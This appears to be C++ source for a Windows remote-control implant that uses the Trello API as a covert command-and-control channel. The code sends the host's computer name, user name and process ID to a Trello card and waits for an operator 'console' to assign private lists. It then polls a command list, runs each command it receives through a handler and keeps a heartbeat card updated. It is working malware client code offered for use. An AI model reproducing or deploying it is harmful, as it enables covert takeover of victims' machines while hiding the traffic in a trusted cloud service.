#include "runtime.h"
#include "commands.h"
#include "terminal.h"

#include "config.h"
#include "../common/http_utils.h"
#include "../common/trello_api.h"
#include "../common/file_transfer.h"
// #include "tools/debug.h"

#include <cstdio>
#include <thread>
#include <chrono>
#include <iostream>
#include <vector>
#include <string>
#include <atomic>
#include <ctime>
#include <windows.h>

std::atomic<int> g_commandPollIntervalSecs{10};

static std::string GetSystemName() {
    char buf[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = sizeof(buf);
    GetComputerNameA(buf, &size);
    return std::string(buf);
}

static std::string GetLocalUserName() {
    char buf[256];
    DWORD size = sizeof(buf);
    GetUserNameA(buf, &size);
    return std::string(buf);
}

static std::string GetPID() {
    return std::to_string(GetCurrentProcessId());
}

static std::string PostSystemConfig(const std::string& sysName,
                                    const std::string& userName,
                                    const std::string& pid) {
    std::string cardName = sysName + "|" + userName + "|" + pid;
    std::string jsonBody =
        "{\"idList\":\"" + JsonEscape(RESULTS_LIST_ID) +
        "\",\"name\":\"" + JsonEscape(cardName) +
        "\",\"desc\":\"\"}";

    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string response = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);

    size_t pos = response.find("\"id\":\"");
    if (pos != std::string::npos) {
        pos += 6;
        size_t end = response.find("\"", pos);
        if (end != std::string::npos)
            return response.substr(pos, end - pos);
    }
    return "";
}

static void CommandPollingLoop(const std::string& cmdListId, const std::string& resListId) {
    // DbgLog("worker", "Command polling started");
    while (true) {
        // DbgLog("worker", "Polling for commands");
        std::string listPath = "/1/lists/" + cmdListId + "/cards?filter=open";
        std::wstring wListPath = BuildPath(listPath);
        std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());

        std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
        std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");

        if (!cardIds.empty()) {
            std::string cmdId   = cardIds[0];
            std::string command = UnescapeJson(cardNames[0]);
            // DbgLog("worker", ("Command received: " + command).c_str());
            HandleCommand(command, cmdId, resListId);
        }

        std::this_thread::sleep_for(std::chrono::seconds(g_commandPollIntervalSecs.load()));
    }
}

static void HeartbeatLoop(const std::string& statusCardId) {
    // DbgLog("worker", "Heartbeat started");
    while (true) {
        std::string putPath = "/1/cards/" + statusCardId + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wPutPath(putPath.begin(), putPath.end());
        std::string putBody = "{\"desc\":\"" + std::to_string(std::time(nullptr)) + "\"}";
        HttpPut(L"api.trello.com", wPutPath.c_str(), putBody);
        // DbgLog("worker", "Heartbeat updated status card");
        std::this_thread::sleep_for(std::chrono::seconds(30));
    }
}

void RunWorker() {
    std::string sysName  = GetSystemName();
    std::string userName = GetLocalUserName();
    std::string pid      = GetPID();

    std::string myCardId = PostSystemConfig(sysName, userName, pid);
    if (myCardId.empty()) {
        // DbgLog("worker", "Registration card failed; retrying in 5s");
        Sleep(5000);
        return;
    }
    // DbgLog("worker", ("Registration card posted: " + myCardId).c_str());

    std::string cmdListId, resListId;
    bool gotLists = false;

    while (!gotLists) {
        std::string cardPath = "/1/cards/" + myCardId + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wCardPath(cardPath.begin(), cardPath.end());
        std::string cardJson = HttpGet(L"api.trello.com", wCardPath.c_str());

        if (!cardJson.empty()) {
            std::string desc = JsonExtractString(cardJson, "desc");
            size_t p1 = desc.find("\"cmdListId\":\"");
            size_t p2 = desc.find("\"resListId\":\"");
            if (p1 != std::string::npos && p2 != std::string::npos) {
                p1 += 13;
                size_t e1 = desc.find("\"", p1);
                cmdListId = desc.substr(p1, e1 - p1);

                p2 += 13;
                size_t e2 = desc.find("\"", p2);
                resListId = desc.substr(p2, e2 - p2);

                gotLists = true;
                // DbgLog("worker", ("Private lists received CMD=" + cmdListId + " RES=" + resListId).c_str());
            }
        }

        if (!gotLists) {
            // DbgLog("worker", "Waiting for console to provision lists");
            Sleep(5000);
        }
    }

    std::string deviceKey = sysName + "|" + userName + "|" + pid;

    std::string statusCardId;
    std::string resp = PostResults(deviceKey, "Device has started polling on the Command list", STATUS_LIST_ID);
    if (resp.empty()) {
        // DbgLog("worker", "Failed to post status message");
        return;
    }
    // DbgLog("worker", "Status message posted");

    size_t pos = resp.find("\"id\":\"");
    if (pos != std::string::npos) {
        pos += 6;
        size_t end = resp.find("\"", pos);
        if (end != std::string::npos) {
            statusCardId = resp.substr(pos, end - pos);
        }
    }

    std::thread cmdThread(CommandPollingLoop, cmdListId, resListId);
    std::thread heartbeatThread(HeartbeatLoop, statusCardId);
    cmdThread.detach();
    heartbeatThread.detach();

    // DbgLog("worker", "Command and heartbeat threads running");
    while (true) {
        std::this_thread::sleep_for(std::chrono::hours(24));
    }
}
